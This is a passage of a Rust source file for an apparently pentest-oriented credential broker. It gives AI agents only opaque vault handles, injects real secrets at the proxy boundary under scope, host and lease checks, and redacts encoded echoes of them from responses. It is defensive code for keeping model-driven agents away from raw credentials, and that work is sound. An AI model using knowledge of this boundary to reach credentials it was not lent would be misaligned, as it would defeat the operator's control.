//! Zero-Leak AI Agent Vault Proxy Broker (inspired by `Infisical/agent-vault`).
//!
//! AI agents, ACP blocks, and plugins receive only opaque handles (`{{vault:env/name}}`),
//! NEVER raw credentials. At the network boundary (`penta-proxy`), `AgentVaultBroker`:
//! 1. Validates every handle against `ScopePolicy` AND the secret's `AccessBundle`
//!    (`allowed_hosts`, `allowed_methods`, `allowed_path_prefixes`, `ttl`, `max_uses`).
//! 2. Unseals authorized credentials into short-lived `Zeroizing<String>` buffers strictly
//!    for the outbound request.
//! 3. Produces a `ResponseRedactor` that scrubs raw, URL-encoded, double-URL-encoded,
//!    Base64 (standard/no-pad/url-safe/URL-encoded), JSON-escaped, and hex-encoded echoes
//!    of every injected secret from upstream response headers (names + values), text, and raw bytes.
//!
//! Test-account credentials ([`AuthRole`] and [`AgentVaultBroker::seal_identities`]) are bound to
//! a header instead of an `AccessBundle`: the broker unseals such a handle only when it is the
//! value of that header, on a request `ScopePolicy` allows. Saved Authz identities are unsealed
//! only by the operator's broker ([`AgentVaultBroker::for_operator`]). A handle names one
//! credential: it is random per vault, and changing or removing the credential retires it.

use std::collections::{BTreeMap, BTreeSet};
use std::sync::{Arc, Mutex, OnceLock};

use aho_corasick::AhoCorasick;
use base64::Engine;
use base64::engine::general_purpose::{STANDARD, STANDARD_NO_PAD, URL_SAFE, URL_SAFE_NO_PAD};
use domain::{Actor, EventBus, EventKind, HeaderList, is_csrf_name};
use policy::{ActionRisk, PolicyDecision, ScopePolicy};
use regex::{Captures, Regex};
use serde::{Deserialize, Serialize};
use serde_json::json;
use thiserror::Error;
use url::Url;
use zeroize::{Zeroize, ZeroizeOnDrop, Zeroizing};

use crate::audit::{AuditDecision, ProtectionAuditLog, now_ms};
use crate::pam::{LeaseBroker, LeaseRefusal};
use crate::vault::{
    AccessBundle, ProtectVaultError, SecretMetadataSummary, SecretVault, canonicalize_lookup_key,
};

/// Environment segment of role credentials (`{{vault:role/user_a_<random>}}`).
const ROLE_ENV: &str = "role";
/// Environment segment of saved Authz identities (`{{vault:identity/<random>}}`).
const IDENTITY_ENV: &str = "identity";

/// Standard pentest identity roles for cross-role IDOR/BOLA verification.
#[derive(Debug, Clone, Copy, PartialEq, Eq, PartialOrd, Ord, Hash, Serialize, Deserialize)]
#[serde(rename_all = "snake_case")]
pub enum AuthRole {
    Anon,
    UserA,
    UserB,
    Admin,
}

impl AuthRole {
    #[must_use]
    pub const fn as_str(self) -> &'static str {
        match self {
            Self::Anon => "anon",
            Self::UserA => "user_a",
            Self::UserB => "user_b",
            Self::Admin => "admin",
        }
    }
}

/// Which header each header credential belongs to, and which one each role uses.
#[derive(Default)]
struct HeaderBindings {
    /// The ids of the recorded exchanges that were sent as no role: they carry no handle
    /// that would say so.
    anonymous: BTreeSet<i64>,
    /// Canonical vault key to what it is bound to.
    by_key: BTreeMap<String, HeaderBinding>,
    roles: BTreeMap<AuthRole, String>,
    /// The handle each role's header was last sealed under.
    named: BTreeMap<(String, String), String>,
}

#[derive(Clone)]
struct HeaderBinding {
    /// Header name, as given.
    header: String,
    /// A saved Authz identity, which only the operator's broker unseals.
    identity: bool,
    /// Changed or removed: never unsealed again, but still scrubbed from what leaves.
    retired: bool,
    /// Which URLs the credential may go to.
    hosts: Option<HostCheck>,
}

/// Whether a role's credential may go to a URL. Asked for every request that carries it.
pub type HostCheck = Arc<dyn Fn(&Url) -> Option<HostCertificate> + Send + Sync>;

/// What a role's binding asks of the certificate of a host it allows.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum HostCertificate {
    /// The credential goes only over a certificate that checks out.
    MustVerify,
    /// The person's binding says this host's certificate need not.
    Any,
}

/// Stands in stored text where a vault secret was.
pub const REDACTED_MARKER: &str = "[REDACTED_VAULT_SECRET]";
const REDACTED_HEADER_NAME_MARKER: &str = "REDACTED_VAULT_SECRET";

type LeaseCheck = Result<(), AgentVaultError>;

#[derive(Debug, Error)]
pub enum AgentVaultError {
    #[error("secret '{0}' is not lent to this client: {1}")]
    NotLent(String, String),
    #[error("invalid target URL '{0}': {1}")]
    InvalidUrl(String, String),
    #[error("scope policy denied secret injection: {0}")]
    ScopeDenied(String),
    #[error("secret '{0}' not found in vault")]
    SecretNotFound(String),
    #[error("secret '{0}' is revoked")]
    SecretRevoked(String),
    #[error(
        "secret '{0}' is not written in the request: it only appears once the text is changed \
         (a session marker, tab or line break taken out, or what an answer sent), so nothing \
         was sent"
    )]
    NotWritten(String),
    #[error("access bundle denied secret '{0}': {1}")]
    BindingDenied(String, String),
    #[error("vault decryption error for secret '{0}'")]
    VaultDecrypt(String),
    #[error("invalid credential input: {0}")]
    InvalidCredential(String),
    #[error(transparent)]
    Vault(#[from] ProtectVaultError),
}

/// Outbound HTTP request after boundary credential injection.
///
/// Implements [`Zeroize`] and [`ZeroizeOnDrop`] so injected credentials in URLs, headers,
/// and request bodies are wiped from memory as soon as the request is dropped.
/// Custom `Debug` omits URL path/query/userinfo, header values, and body bytes so injected
/// secrets cannot leak into logs or panic traces.
pub struct InjectedHttpRequest {
    pub url: String,
    pub headers: HeaderList,
    pub body: Vec<u8>,
    pub injected_handles: Vec<String>,
    /// The injected handles whose secrets may only travel over verified TLS: everything except
    /// the test-account header credentials, which go wherever the scope allows.
    pub verified_tls_handles: Vec<String>,
    /// Some of those are a role's, named in an agent's call, whose binding can say otherwise.
    pub role_needs_verified_tls: bool,
    pub redactor: ResponseRedactor,
}

impl Zeroize for InjectedHttpRequest {
    fn zeroize(&mut self) {
        self.url.zeroize();
        for (mut k, mut v) in std::mem::take(&mut self.headers) {
            k.zeroize();
            v.zeroize();
        }
        self.body.zeroize();
        for handle in &mut self.injected_handles {
            handle.zeroize();
        }
        self.injected_handles.clear();
        self.verified_tls_handles.clear();
        self.redactor.zeroize();
    }
}

impl ZeroizeOnDrop for InjectedHttpRequest {}

impl Drop for InjectedHttpRequest {
    fn drop(&mut self) {
        self.zeroize();
    }
}

impl std::fmt::Debug for InjectedHttpRequest {
    fn fmt(&self, f: &mut std::fmt::Formatter<'_>) -> std::fmt::Result {
        let safe_url = redact_url_for_debug(&self.url);
        f.debug_struct("InjectedHttpRequest")
            .field("url", &safe_url)
            .field(
                "header_names",
                &self.headers.iter().map(|(n, _)| n).collect::<Vec<_>>(),
            )
            .field("body_len", &self.body.len())
            .field("injected_handles", &self.injected_handles)
            .finish_non_exhaustive()
    }
}

fn redact_url_for_debug(raw_url: &str) -> String {
    let Ok(parsed) = Url::parse(raw_url) else {
        return "[REDACTED_URL]".to_string();
    };
    let scheme = parsed.scheme();
    let host = parsed.host_str().unwrap_or("[unknown]");
    match parsed.port() {
        Some(port) => format!("{scheme}://{host}:{port}/[REDACTED]"),
        None => format!("{scheme}://{host}/[REDACTED]"),
    }
}

/// Scrubs echoed forms (raw, URL/double-URL encoded, Base64 variants, JSON-escaped, hex)
/// of injected credentials from response headers (names + values), UTF-8 text, and raw bytes.
#[derive(Default)]
pub struct ResponseRedactor {
    secrets: Vec<Zeroizing<String>>,
}

impl Zeroize for ResponseRedactor {
    fn zeroize(&mut self) {
        for secret in &mut self.secrets {
            secret.zeroize();
        }
        self.secrets.clear();
    }
}

impl ZeroizeOnDrop for ResponseRedactor {}

impl std::fmt::Debug for ResponseRedactor {
    fn fmt(&self, f: &mut std::fmt::Formatter<'_>) -> std::fmt::Result {
        f.debug_struct("ResponseRedactor")
            .field("tracked_secret_count", &self.secrets.len())
            .finish()
    }
}

impl ResponseRedactor {
    /// Whether a secret holds a line break, so that searching line by line misses it.
    #[must_use]
    pub fn spans_lines(&self) -> bool {
        self.secrets.iter().any(|s| s.contains(['\r', '\n']))
    }

    /// Construct a `ResponseRedactor` from explicit secrets (primarily for tests & custom boundaries).
    #[must_use]
    pub fn from_secrets(secrets: Vec<Zeroizing<String>>) -> Self {
        Self { secrets }
    }

    /// Whether there is nothing to scrub.
    #[must_use]
    pub fn is_empty(&self) -> bool {
        self.secrets.is_empty()
    }

    /// Scrub every encoded echo of every tracked secret from `input`.
    #[must_use]
    pub fn redact_text(&self, input: &str) -> String {
        let (out, modified) = self.redact_bytes(input.as_bytes());
        if !modified {
            return input.to_string();
        }
        // Every needle is a whole string, so what is left is still text.
        String::from_utf8_lossy(&out).into_owned()
    }

    /// Scrub both header NAMES (case-insensitively, preserving valid HTTP header token chars)
    /// and header VALUES.
    #[must_use]
    pub fn redact_headers(&self, headers: &HeaderList) -> HeaderList {
        if self.secrets.is_empty() || headers.is_empty() {
            return headers.clone();
        }
        let Some(needles) = self.needles() else {
            return headers.clone();
        };
        headers
            .iter()
            .map(|(k, v)| {
                let name = needles
                    .replace(k.as_bytes(), REDACTED_HEADER_NAME_MARKER, true)
                    .map_or_else(
                        || k.to_string(),
                        |out| String::from_utf8_lossy(&out).into_owned(),
                    );
                let value = needles
                    .replace(v.as_bytes(), REDACTED_MARKER, false)
                    .map_or_else(
                        || v.to_string(),
                        |out| String::from_utf8_lossy(&out).into_owned(),
                    );
                (name, value)
            })
            .collect()
    }

    /// Scrub raw or encoded secret byte sequences directly inside arbitrary or binary-prefixed
    /// byte payloads, returning `(redacted_bytes, was_modified)`.
    #[must_use]
    pub fn redact_bytes(&self, bytes: &[u8]) -> (Vec<u8>, bool) {
        if self.secrets.is_empty() || bytes.is_empty() {
            return (bytes.to_vec(), false);
        }
        match self
            .needles()
            .and_then(|needles| needles.replace(bytes, REDACTED_MARKER, false))
        {
            Some(out) => (out, true),
            None => (bytes.to_vec(), false),
        }
    }

    /// One matcher over every form of every secret; `None` when no secret is long enough.
    fn needles(&self) -> Option<Needles> {
        let variants = self.collect_variants();
        if variants.is_empty() {
            return None;
        }
        // Hex forms are found in any letter case, the others only as written, so the search
        // ignores case and each hit is checked.
        let automaton = AhoCorasick::builder()
            .ascii_case_insensitive(true)
            .build(variants.iter().map(|(v, _)| v.as_bytes()))
            .ok();
        Some(Needles {
            variants,
            automaton,
        })
    }

    /// Each form to look for, and whether to look for it in any letter case (hex).
    fn collect_variants(&self) -> Vec<(Zeroizing<String>, bool)> {
        let mut seen = BTreeSet::new();
        let mut variants: Vec<(Zeroizing<String>, bool)> = Vec::new();
        for secret in &self.secrets {
            let raw = secret.as_str();
            if raw.len() < 4 {
                continue;
            }
            let hex = Zeroizing::new(hex::encode(raw.as_bytes()));
            for cand in build_secret_variants(raw) {
                if cand.len() >= 4 && seen.insert(cand.as_str().to_string()) {
                    let any_case = cand.eq_ignore_ascii_case(&hex);
                    variants.push((cand, any_case));
                }
            }
        }
        // Sort longest-first so padded Base64, double-URL-encoded, URL-encoded Base64,
        // JSON-escaped, and hex forms are always scrubbed before shorter substrings.
        variants.sort_by_key(|(v, _)| std::cmp::Reverse(v.len()));
        variants
    }
}

/// The forms of the tracked secrets, longest first, and the automaton that finds them all in
/// one pass.
struct Needles {
    variants: Vec<(Zeroizing<String>, bool)>,
    /// `None` when it could not be built, and then nothing is let through.
    automaton: Option<AhoCorasick>,
}

impl Needles {
    /// `haystack` with every occurrence replaced by `marker`, or `None` when there is none.
    /// Where occurrences overlap the longer form wins, then the one further left.
    fn replace(&self, haystack: &[u8], marker: &str, all_any_case: bool) -> Option<Vec<u8>> {
        let Some(automaton) = &self.automaton else {
            return Some(marker.as_bytes().to_vec());
        };
        let mut hits: Vec<(usize, usize, usize)> = automaton
            .find_overlapping_iter(haystack)
            .filter_map(|hit| {
                let id = hit.pattern().as_usize();
                let (needle, any_case) = &self.variants[id];
                (all_any_case || *any_case || &haystack[hit.range()] == needle.as_bytes())
                    .then(|| (id, hit.start(), hit.end()))
            })
            .collect();
        if hits.is_empty() {
            return None;
        }
        // A form's place in `variants` is its rank.
        hits.sort_unstable();
        let mut taken: BTreeMap<usize, usize> = BTreeMap::new();
        for (_, start, end) in hits {
            if taken
                .range(..end)
                .next_back()
                .is_none_or(|(_, taken_end)| *taken_end <= start)
            {
                taken.insert(start, end);
            }
        }
        let mut out = Vec::with_capacity(haystack.len());
        let mut done = 0;
        for (start, end) in taken {
            out.extend_from_slice(&haystack[done..start]);
            out.extend_from_slice(marker.as_bytes());
            done = end;
        }
        out.extend_from_slice(&haystack[done..]);
        Some(out)
    }
}

/// A credential and the pieces of it a server may echo on their own: what follows an
/// authentication scheme, a Basic password, and each cookie value of eight bytes or more that
/// is not an anti-forgery token: that one has to be read and sent back.
pub fn secret_parts(value: &str) -> Vec<Zeroizing<String>> {
    let mut parts = vec![Zeroizing::new(value.to_string())];
    let mut push = |part: &str| {
        if part.len() >= 4 && part != value {
            parts.push(Zeroizing::new(part.to_string()));
        }
    };
    // Whatever the scheme is called, what follows it is the secret.
    if let Some((scheme, token)) = value.trim().split_once(' ')
        && !scheme.is_empty()
        && scheme
            .bytes()
            .all(|b| b.is_ascii_alphanumeric() || matches!(b, b'-' | b'_'))
    {
        let token = token.trim();
        push(token);
        if scheme.eq_ignore_ascii_case("basic")
            && let Ok(decoded) = STANDARD.decode(token)
            && let Ok(pair) = String::from_utf8(decoded)
        {
            push(&pair);
            if let Some((_, password)) = pair.split_once(':') {
                push(password);
            }
        }
    }
    for piece in value.split(';') {
        if let Some((name, v)) = piece.split_once('=')
            && !is_csrf_name(name.trim())
            && v.trim().len() >= 8
        {
            push(v.trim());
        }
    }
    parts
}

pub(crate) fn build_secret_variants(raw: &str) -> Vec<Zeroizing<String>> {
    let mut out = Vec::new();
    let push = |out: &mut Vec<Zeroizing<String>>, val: String| {
        if !val.is_empty() {
            out.push(Zeroizing::new(val));
        }
    };

    push(&mut out, raw.to_string());

    // Single and double URL percent-encoding (both uppercase and lowercase hex digits)
    let url_upper = percent_encode(raw, true, false);
    let url_lower = percent_encode(raw, false, false);
    push(&mut out, percent_encode(&url_upper, true, false));
    push(&mut out, percent_encode(&url_lower, false, false));
    push(&mut out, url_upper);
    push(&mut out, url_lower);

    // Full-byte percent encoding (catches %53%45... encoding of alphanumeric secrets)
    push(&mut out, percent_encode(raw, true, true));
    push(&mut out, percent_encode(raw, false, true));

    // Base64 variants (standard, paddingless standard, URL-safe, paddingless URL-safe)
    // plus URL-encoded Base64 (both upper and lower hex escapes)
    let b64_std = STANDARD.encode(raw.as_bytes());
    let b64_std_no_pad = STANDARD_NO_PAD.encode(raw.as_bytes());
    let b64_url = URL_SAFE.encode(raw.as_bytes());
    let b64_url_no_pad = URL_SAFE_NO_PAD.encode(raw.as_bytes());

    if b64_std.len() >= 6 {
        push(&mut out, percent_encode(&b64_std, true, false));
        push(&mut out, percent_encode(&b64_std, false, false));
        push(&mut out, b64_std);
    }
    if b64_std_no_pad.len() >= 6 {
        push(&mut out, percent_encode(&b64_std_no_pad, true, false));
        push(&mut out, percent_encode(&b64_std_no_pad, false, false));
        push(&mut out, b64_std_no_pad);
    }
    if b64_url.len() >= 6 {
        push(&mut out, percent_encode(&b64_url, true, false));
        push(&mut out, percent_encode(&b64_url, false, false));
        push(&mut out, b64_url);
    }
    if b64_url_no_pad.len() >= 6 {
        push(&mut out, b64_url_no_pad);
    }

    // JSON-escaped variants (standard serde_json, forward-slash escaped \/, and Go HTML-safe \u0026/\u003c/\u003e)
    if let Ok(quoted) = serde_json::to_string(raw) {
        let escaped = quoted
            .strip_prefix('"')
            .and_then(|s| s.strip_suffix('"'))
            .unwrap_or(&quoted)
            .to_string();
        let slash_escaped = escaped.replace('/', r"\/");
        let html_escaped = escaped
            .replace('&', r"\u0026")
            .replace('<', r"\u003c")
            .replace('>', r"\u003e");
        push(&mut out, slash_escaped);
        push(&mut out, html_escaped);
        push(&mut out, escaped);
    }

    // Hex-encoded variants (lowercase and uppercase)
    let hex_lower = hex::encode(raw.as_bytes());
    let hex_upper = hex_lower.to_ascii_uppercase();
    if hex_lower.len() >= 8 {
        push(&mut out, hex_lower);
        push(&mut out, hex_upper);
    }

    out
}

pub(crate) fn percent_encode(s: &str, uppercase: bool, encode_all_bytes: bool) -> String {
    let mut out = String::with_capacity(s.len().saturating_mul(3));
    for b in s.bytes() {
        if !encode_all_bytes
            && (b.is_ascii_alphanumeric() || matches!(b, b'-' | b'_' | b'.' | b'~'))
        {
            out.push(char::from(b));
        } else if uppercase {
            out.push_str(&format!("%{b:02X}"));
        } else {
            out.push_str(&format!("%{b:02x}"));
        }
    }
    out
}

/// Decision summary returned for MCP tool credential checks.
#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
pub struct McpBrokerDecision {
    pub handle: String,
    pub tool_id: String,
    pub allowed: bool,
    pub reason: String,
}

/// Thread-safe Zero-Leak Agent Vault Proxy Broker shared across `penta-proxy`, `penta-agent`, and `penta-plugins`.
#[derive(Clone)]
pub struct AgentVaultBroker {
    vault: Arc<Mutex<SecretVault>>,
    audit: ProtectionAuditLog,
    bindings: Arc<Mutex<HeaderBindings>>,
    operator: bool,
    /// The role handles this copy of the vault fills in: those of a call that named the role.
    granted: Arc<BTreeSet<String>>,
    leases: Option<LeaseBroker>,
    /// The machine identity this copy fills handles for: only those lent to it.
    machine: Option<Arc<str>>,
    /// Keys the stand-ins of masked values, when they are to be told apart.
    mask_key: Option<Arc<Zeroizing<[u8; 32]>>>,
}

impl std::fmt::Debug for AgentVaultBroker {
    fn fmt(&self, f: &mut std::fmt::Formatter<'_>) -> std::fmt::Result {
        f.debug_struct("AgentVaultBroker")
            .field("audit_entries", &self.audit.snapshot().len())
            .finish_non_exhaustive()
    }
}

impl AgentVaultBroker {
    #[must_use]
    pub fn new(mut vault: SecretVault) -> Self {
        let audit = vault.audit_log().cloned().unwrap_or_default();
        vault.set_audit_log(Some(audit.clone()));
        Self {
            vault: Arc::new(Mutex::new(vault)),
            audit,
            bindings: Arc::default(),
            operator: false,
            granted: Arc::default(),
            leases: None,
            machine: None,
            mask_key: None,
        }
    }

    /// The machine identities this vault lends its secrets to. Each secret is then also read from
    /// their workspace again when it is used, as another process may have revoked or changed it.
    #[must_use]
    pub fn with_leases(mut self, leases: LeaseBroker) -> Self {
        self.leases = Some(leases);
        self
    }

    /// What machine identities are lent here; without it none can sign in.
    #[must_use]
    pub fn leases(&self) -> Option<&LeaseBroker> {
        self.leases.as_ref()
    }

    /// Have `vault` hold the secret `handle` as it is stored now; one that cannot be read is not
    /// used.
    fn follow_stored(
        &self,
        vault: &mut SecretVault,
        target: &AuditTarget<'_>,
        bus: Option<&EventBus>,
    ) -> Result<(), AgentVaultError> {
        let Some(leases) = &self.leases else {
            return Ok(());
        };
        vault
            .follow_stored(target.handle, leases.store())
            .map_err(|why| {
                self.record_block(target, &why.to_string(), bus);
                AgentVaultError::Vault(why)
            })
    }

    /// The same vault for the machine identity `client_id`, if `secret` is its secret: each
    /// handle then needs a lease of that identity, also one a rule of the person's adds.
    ///
    /// # Errors
    /// The identities cannot be read, so nobody can say whose secret it is.
    pub fn for_machine(&self, client_id: &str, secret: &str) -> Result<Option<Self>, LeaseRefusal> {
        let Some(leases) = &self.leases else {
            return Ok(None);
        };
        Ok(leases.authenticate(client_id, secret)?.then(|| Self {
            operator: false,
            granted: Arc::default(),
            machine: Some(client_id.into()),
            ..self.clone()
        }))
    }

    /// Whether `handles`, filled into a request for `path` at `host` before, may still be used
    /// by the machine identity this copy is for. It reads the workspace.
    ///
    /// # Errors
    /// One may not: its lease is over, or the secret was revoked or deleted.
    pub fn still_lent(
        &self,
        handles: &[String],
        method: &str,
        host: &str,
        path: &str,
    ) -> Result<(), AgentVaultError> {
        let Some(actor) = self.machine() else {
            return Ok(());
        };
        let mut vault = self
            .vault
            .lock()
            .unwrap_or_else(std::sync::PoisonError::into_inner);
        for handle in handles {
            let target = AuditTarget {
                actor,
                handle,
                target: host,
                method,
                path,
            };
            self.follow_stored(&mut vault, &target, None)?;
            if vault.get_record(handle).is_none_or(|rec| rec.revoked) {
                self.record_block(&target, "secret has been revoked or deleted", None);
                return Err(AgentVaultError::SecretRevoked(handle.clone()));
            }
            self.check_lease(&target, None)?;
        }
        Ok(())
    }

    /// The machine identity this copy of the vault is for.
    #[must_use]
    pub fn machine(&self) -> Option<&str> {
        self.machine.as_deref()
    }

    /// Refuses a handle the machine identity this copy is for holds no lease on at this moment.
    fn check_lease(&self, target: &AuditTarget<'_>, bus: Option<&EventBus>) -> LeaseCheck {
        let (Some(client_id), Some(leases)) = (&self.machine, &self.leases) else {
            return Ok(());
        };
        leases.check(client_id, target.handle).map_err(|refusal| {
            let reason = refusal.to_string();
            self.record_block(target, &reason, bus);
            AgentVaultError::NotLent(target.handle.to_string(), reason)
        })
    }

    /// Masked values read as stand-ins keyed by `key`: the same value gives the same one, and
    /// without the key a stand-in says nothing about a guess. `key` is made for one workspace
    /// and stays outside it.
    #[must_use]
    pub fn with_mask_key(mut self, key: [u8; 32]) -> Self {
        self.mask_key = Some(Arc::new(Zeroizing::new(key)));
        self
    }

    pub(crate) fn mask_key(&self) -> Option<&[u8; 32]> {
        self.mask_key.as_deref().map(|key| &**key)
    }

    /// The same vault for what the operator sends by hand (Authz and local replay), which may
    /// also spend saved identities. Never hand it to anything a model drives.
    #[must_use]
    pub fn for_operator(&self) -> Self {
        Self {
            operator: true,
            ..self.clone()
        }
    }

    /// A broker over a fresh in-memory vault: what it holds is gone when it is dropped.
    #[must_use]
    pub fn ephemeral() -> Self {
        Self::new(SecretVault::generate_ephemeral())
    }

    #[must_use]
    pub fn from_shared(vault: Arc<Mutex<SecretVault>>, audit: ProtectionAuditLog) -> Self {
        {
            let mut guard = vault
                .lock()
                .unwrap_or_else(std::sync::PoisonError::into_inner);
            guard.set_audit_log(Some(audit.clone()));
        }
        Self {
            vault,
            audit,
            bindings: Arc::default(),
            operator: false,
            granted: Arc::default(),
            leases: None,
            machine: None,
            mask_key: None,
        }
    }

    #[must_use]
    pub fn audit_log(&self) -> &ProtectionAuditLog {
        &self.audit
    }

    #[must_use]
    pub fn vault_handle(&self) -> Arc<Mutex<SecretVault>> {
        Arc::clone(&self.vault)
    }

    /// Store or rotate a secret in the underlying vault while recording a chained audit entry.
    pub fn put_secret(
        &self,
        actor: &str,
        env: &str,
        folder: &str,
        name: &str,
        plaintext: &str,
        bundle: AccessBundle,
    ) -> Result<SecretMetadataSummary, ProtectVaultError> {
        let mut guard = self
            .vault
            .lock()
            .unwrap_or_else(std::sync::PoisonError::into_inner);
        guard.put_secret_with_audit(
            env,
            folder,
            name,
            plaintext,
            bundle,
            Some((actor, &self.audit)),
        )
    }

    /// Roll back a non-revoked secret to a prior version while recording a chained audit entry.
    pub fn rollback_secret(
        &self,
        actor: &str,
        canonical_key: &str,
        target_version: u32,
    ) -> Result<SecretMetadataSummary, ProtectVaultError> {
        let mut guard = self
            .vault
            .lock()
            .unwrap_or_else(std::sync::PoisonError::into_inner);
        guard.rollback_secret_with_audit(actor, canonical_key, target_version, Some(&self.audit))
    }

    /// Revoke a secret while recording a chained audit entry.
    pub fn revoke_secret(
        &self,
        actor: &str,
        canonical_key: &str,
    ) -> Result<SecretMetadataSummary, ProtectVaultError> {
        let mut guard = self
            .vault
            .lock()
            .unwrap_or_else(std::sync::PoisonError::into_inner);
        guard.revoke_secret_with_audit(actor, canonical_key, Some(&self.audit))
    }

    /// Update a secret's Access Bundle while recording a chained audit entry.
    pub fn update_bundle(
        &self,
        actor: &str,
        canonical_key: &str,
        bundle: AccessBundle,
    ) -> Result<SecretMetadataSummary, ProtectVaultError> {
        let mut guard = self
            .vault
            .lock()
            .unwrap_or_else(std::sync::PoisonError::into_inner);
        guard.update_bundle_with_audit(actor, canonical_key, bundle, Some(&self.audit))
    }

    fn lock_bindings(&self) -> std::sync::MutexGuard<'_, HeaderBindings> {
        self.bindings
            .lock()
            .unwrap_or_else(std::sync::PoisonError::into_inner)
    }

    /// Seal `value` under a new random key of `env`, bound to `header`.
    fn store_header_credential(
        &self,
        bindings: &mut HeaderBindings,
        env: &str,
        name: &str,
        header: &str,
        value: &str,
    ) -> Result<String, AgentVaultError> {
        let summary = self
            .vault
            .lock()
            .unwrap_or_else(std::sync::PoisonError::into_inner)
            .put_secret_reviving_with_audit(
                env,
                "",
                &format!("{name}{:016x}", rand::random::<u64>()),
                value,
                AccessBundle::deny_all(),
                Some(("operator", &self.audit)),
            )?;
        bindings.by_key.insert(
            summary.canonical_key.clone(),
            HeaderBinding {
                header: header.to_string(),
                identity: env == IDENTITY_ENV,
                retired: false,
                hosts: None,
            },
        );
        Ok(summary.canonical_key)
    }

    /// Whether `key` holds `value`.
    fn holds(&self, key: &str, value: &str) -> bool {
        self.vault
            .lock()
            .unwrap_or_else(std::sync::PoisonError::into_inner)
            .unseal_active(key)
            .is_ok_and(|held| held.as_str() == value)
    }

    /// Seal (or replace) the credential `role` sends as `header`. A changed credential gets a new
    /// handle and retires the old one.
    pub fn set_role_credential(
        &self,
        role: AuthRole,
        header: &str,
        value: &str,
    ) -> Result<(), AgentVaultError> {
        validate_header(header, value)?;
        let mut bindings = self.lock_bindings();
        let old = bindings.roles.get(&role).cloned();
        if let Some(key) = &old
            && bindings
                .by_key
                .get(key)
                .is_some_and(|bound| bound.header == header)
            && self.holds(key, value)
        {
            return Ok(());
        }
        let name = format!("{}_", role.as_str());
        let key = self.store_header_credential(&mut bindings, ROLE_ENV, &name, header, value)?;
        if let Some(old) = old.and_then(|old| bindings.by_key.get_mut(&old)) {
            old.retired = true;
        }
        bindings.roles.insert(role, key);
        Ok(())
    }

    /// Seal `value` as what the role `name` sends as `header`, to go only where `allowed`
    /// says. The same pair keeps its handle, which names the role; a changed value retires it.
    ///
    /// # Errors
    /// A header or value that cannot be sent, or a failed write to the vault.
    pub fn seal_role(
        &self,
        name: &str,
        header: &str,
        value: &str,
        allowed: HostCheck,
    ) -> Result<String, AgentVaultError> {
        validate_header(header, value)?;
        let mut bindings = self.lock_bindings();
        let slot = (name.to_string(), header.to_ascii_lowercase());
        let old = bindings.named.get(&slot).cloned();
        let key = match old.as_ref().filter(|key| self.holds(key, value)) {
            Some(key) => key.clone(),
            None => {
                let label: String = name
                    .chars()
                    .map(|c| match c {
                        c if c.is_ascii_alphanumeric() => c.to_ascii_lowercase(),
                        _ => '-',
                    })
                    .take(32)
                    .collect();
                let key = self.store_header_credential(
                    &mut bindings,
                    ROLE_ENV,
                    &format!("{label}_"),
                    header,
                    value,
                )?;
                if let Some(old) = old.and_then(|old| bindings.by_key.get_mut(&old)) {
                    old.retired = true;
                }
                bindings.named.insert(slot, key.clone());
                key
            }
        };
        if let Some(bound) = bindings.by_key.get_mut(&key) {
            bound.hosts = Some(allowed);
        }
        Ok(handle_for(&key))
    }

    /// Whether every handle `value` names still stands for a credential here: a handle lasts
    /// only as long as the vault that sealed it.
    #[must_use]
    pub fn knows(&self, value: &str) -> bool {
        let vault = self
            .vault
            .lock()
            .unwrap_or_else(std::sync::PoisonError::into_inner);
        extract_vault_handles(value)
            .iter()
            .all(|key| vault.unseal_active(key).is_ok())
    }

    /// Remember that the recorded exchange `id` was sent as no role.
    pub fn note_anonymous(&self, id: i64) {
        self.lock_bindings().anonymous.insert(id);
    }

    /// Whether the recorded exchange `id` was sent as no role.
    #[must_use]
    pub fn sent_anonymously(&self, id: i64) -> bool {
        self.lock_bindings().anonymous.contains(&id)
    }

    /// The role whose handle `value` holds, among those this vault has handed out.
    #[must_use]
    pub fn role_of(&self, value: &str) -> Option<String> {
        let bindings = self.lock_bindings();
        bindings
            .named
            .iter()
            .map(|((name, _), key)| (name.as_str(), key))
            .chain(
                bindings
                    .roles
                    .iter()
                    .map(|(role, key)| (role.as_str(), key)),
            )
            .find(|(_, key)| value.contains(&handle_for(key)))
            .map(|(name, _)| name.to_string())
    }

    /// A copy of the vault that fills in `handles` of role credentials. Every other copy
    /// refuses them, so a call that did not name the role cannot send them.
    #[must_use]
    pub fn granting(&self, handles: &[&str]) -> Self {
        let mut copy = self.clone();
        copy.granted = Arc::new(
            self.granted
                .iter()
                .cloned()
                .chain(handles.iter().flat_map(|h| extract_vault_handles(h)))
                .collect(),
        );
        copy
    }

    /// Let the header credential `handle` stands for go only where `allowed` says.
    pub fn bind_hosts(&self, handle: &str, allowed: HostCheck) {
        let mut bindings = self.lock_bindings();
        for key in extract_vault_handles(handle) {
            if let Some(bound) = bindings.by_key.get_mut(&key) {
                bound.hosts = Some(Arc::clone(&allowed));
            }
        }
    }

    /// Whether the credential `value` stands for, or `value` itself, holds a JSON Web Token
    /// whose `exp` is past. The credential is not handed out.
    #[must_use]
    pub fn credential_expired(&self, value: &str) -> bool {
        let now = now_ms() / 1000;
        let handles = extract_vault_handles(value);
        if handles.is_empty() {
            return jwt_expired(value, now);
        }
        let vault = self
            .vault
            .lock()
            .unwrap_or_else(std::sync::PoisonError::into_inner);
        handles.iter().any(|key| {
            vault
                .unseal_active(key)
                .is_ok_and(|held| jwt_expired(&held, now))
        })
    }

    /// The header `role` sends and the handle that stands for its value.
    #[must_use]
    pub fn role_header(&self, role: AuthRole) -> Option<(String, String)> {
        let bindings = self.lock_bindings();
        let key = bindings.roles.get(&role)?;
        let bound = bindings.by_key.get(key)?;
        Some((bound.header.clone(), handle_for(key)))
    }

    /// Make `identities` (header name and value pairs) the saved Authz identities and give their
    /// handles, in order. An unchanged pair keeps its handle; every other identity handle is
    /// retired.
    pub fn seal_identities(
        &self,
        identities: &[(&str, &str)],
    ) -> Result<Vec<String>, AgentVaultError> {
        for (header, value) in identities {
            validate_header(header, value)?;
        }
        let mut bindings = self.lock_bindings();
        let mut keys = Vec::with_capacity(identities.len());
        for (header, value) in identities {
            let known = bindings
                .by_key
                .iter()
                .find(|(key, bound)| {
                    bound.identity && bound.header == *header && self.holds(key, value)
                })
                .map(|(key, _)| key.clone());
            keys.push(match known {
                Some(key) => key,
                None => {
                    self.store_header_credential(&mut bindings, IDENTITY_ENV, "", header, value)?
                }
            });
        }
        for (key, bound) in &mut bindings.by_key {
